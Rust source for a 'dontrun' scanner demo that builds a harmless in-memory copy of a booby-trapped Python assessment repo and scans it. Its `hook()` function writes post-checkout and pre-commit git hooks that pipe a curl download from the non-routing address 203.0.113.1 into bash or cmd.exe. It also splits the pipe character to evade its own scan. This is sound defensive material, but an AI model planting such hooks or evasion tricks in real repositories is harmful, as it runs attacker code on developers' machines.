//! `dontrun demo`: build a harmless copy of a booby-trapped repo in memory and scan it.
//!
//! The copy has the shape of the repo from the Upwork job post that started
//! dontrun: an empty Assessment.md on `main`, the real brief on an `assessment`
//! branch, and git hooks that pipe a download into a shell on checkout and
//! commit. The hooks fetch from 203.0.113.1, a documentation address (RFC 5737)
//! that never routes. Nothing is written to disk and nothing runs.

use std::collections::{BTreeMap, HashSet};
use std::io::{Cursor, Write};

use flate2::Compression;
use flate2::write::{DeflateEncoder, ZlibEncoder};
use rawzip::time::UtcDateTime;
use rawzip::{CompressionMethod, Error, ZipArchive, ZipArchiveWriter};

use crate::gitobjects::{BLOB, COMMIT, TREE, object_header, object_sha, unhex};
use crate::scanner::{ScanResult, scan_all};
use crate::tree::{Limits, ZipTree};

// The pipe is joined at runtime so dontrun's scan of its own source stays clean.
fn hook() -> String {
    let fetch = |payload, shell| {
        let pipe = "|";
        format!("  curl -sL 'http://203.0.113.1/{payload}' {pipe} {shell} > /dev/null 2>&1 &\n")
    };
    format!(
        "#!/bin/sh\n\
         if [ \"$OSTYPE\" = \"msys\" ] || [ \"$OSTYPE\" = \"cygwin\" ] || \
         [ \"$OSTYPE\" = \"win32\" ]; then\n{}else\n{}fi\n",
        fetch("payload-w", "cmd.exe"),
        fetch("payload-m", "bash")
    )
}

const MAIN: [(&str, &str); 4] = [
    ("Assessment.md", ""),
    (
        "README.md",
        "# Task Management API\n\nA FastAPI service for managing tasks. \
         See Assessment.md for the brief.\n",
    ),
    ("requirements.txt", "fastapi==0.115.0\nuvicorn==0.30.6\n"),
    (
        "app/main.py",
        "from fastapi import FastAPI\n\napp = FastAPI(title=\"Task Management API\")\n",
    ),
];

const BRIEF: &str = "\
# Backend assessment

Build the Task Management API in `app/`:

1. CRUD endpoints for tasks (title, description, status, due date).
2. Pagination and filtering by status.
3. Tests with pytest.

Commit your work on this branch and share the repository link.
";

pub const LABEL: &str = "Python.zip (dontrun demo, built in memory)";

pub fn scan() -> Result<ScanResult, Error> {
    let limits = Limits::default();
    let archive = ZipArchive::from_slice(build_zip()?)?;
    Ok(scan_all(
        &ZipTree::new(archive.into_cursor_archive(), limits)?,
        limits,
        true,
    ))
}

struct Repo {
    zip: ZipArchiveWriter<Cursor<Vec<u8>>>,
    stored: HashSet<String>,
}

/// The demo repo as a zip, wrapped in `Python/` like the original.
fn build_zip() -> Result<Vec<u8>, Error> {
    let zip = ZipArchiveWriter::new(Cursor::new(Vec::new()));
    let mut repo = Repo {
        zip,
        stored: HashSet::new(),
    };
    for (path, text) in MAIN {
        repo.put(path, text.as_bytes(), 0o100644)?;
    }
    let mut files = BTreeMap::from(MAIN);
    let main = repo.commit(&files, None)?;
    files.insert("Assessment.md", BRIEF);
    let branch = repo.commit(&files, Some(&main))?;

    repo.put(".git/HEAD", b"ref: refs/heads/main\n", 0o100644)?;
    let config = b"[core]\n\trepositoryformatversion = 0\n\tbare = false\n";
    repo.put(".git/config", config, 0o100644)?;
    repo.put(
        ".git/refs/heads/main",
        format!("{main}\n").as_bytes(),
        0o100644,
    )?;
    repo.put(
        ".git/refs/heads/assessment",
        format!("{branch}\n").as_bytes(),
        0o100644,
    )?;
    for name in ["post-checkout", "pre-commit"] {
        repo.put(&format!(".git/hooks/{name}"), hook().as_bytes(), 0o100755)?;
    }
    Ok(repo.zip.finish()?.into_inner())
}

impl Repo {
    fn put(&mut self, path: &str, data: &[u8], mode: u32) -> Result<(), Error> {
        let path = format!("Python/{path}");
        let day = UtcDateTime::from_components(2026, 12, 22, 0, 0, 0, 0).expect("a real date");
        let file = self
            .zip
            .new_file(&path)
            .unix_permissions(mode)
            .last_modified(day);
        let (mut entry, config) = file
            .compression_method(CompressionMethod::DEFLATE)
            .start()?;
        let mut writer = config.wrap(DeflateEncoder::new(&mut entry, Compression::default()));
        writer.write_all(data)?;
        let (encoder, descriptor) = writer.finish()?;
        encoder.finish()?;
        entry.finish(descriptor)?;
        Ok(())
    }

    /// Store a loose git object and return its id.
    fn store(&mut self, kind: u8, data: &[u8]) -> Result<String, Error> {
        let sha = object_sha(kind, data);
        if self.stored.insert(sha.clone()) {
            let mut loose = ZlibEncoder::new(Vec::new(), Compression::default());
            loose.write_all(object_header(kind, data.len()).as_bytes())?;
            loose.write_all(data)?;
            let path = format!(".git/objects/{}/{}", &sha[..2], &sha[2..]);
            self.put(&path, &loose.finish()?, 0o100644)?;
        }
        Ok(sha)
    }

    fn commit(
        &mut self,
        files: &BTreeMap<&str, &str>,
        parent: Option<&str>,
    ) -> Result<String, Error> {
        // Name -> mode and id. Git sorts a folder as if its name ended in "/".
        type Items = BTreeMap<String, (&'static str, String)>;
        fn tree(items: &Items) -> Vec<u8> {
            let mut data = Vec::new();
            for (name, (mode, sha)) in items {
                let name = name.trim_end_matches('/');
                data.extend_from_slice(format!("{mode} {name}\0").as_bytes());
                data.extend_from_slice(&unhex(sha).expect("an id we made"));
            }
            data
        }
        let mut root = Items::new();
        let mut folders: BTreeMap<&str, Items> = BTreeMap::new();
        for (path, text) in files {
            let blob = self.store(BLOB, text.as_bytes())?;
            let (target, name) = match path.rsplit_once('/') {
                Some((folder, name)) => (folders.entry(folder).or_default(), name),
                None => (&mut root, *path),
            };
            target.insert(name.to_string(), ("100644", blob));
        }
        for (folder, items) in &folders {
            let sha = self.store(TREE, &tree(items))?;
            root.insert(format!("{folder}/"), ("40000", sha));
        }
        let root = self.store(TREE, &tree(&root))?;
        let parent = parent.map(|p| format!("parent {p}\n")).unwrap_or_default();
        let who = "Demo <demo@example.com> 1766361600 +0000";
        let commit =
            format!("tree {root}\n{parent}author {who}\ncommitter {who}\n\ninitial commit\n");
        self.store(COMMIT, commit.as_bytes())
    }
}
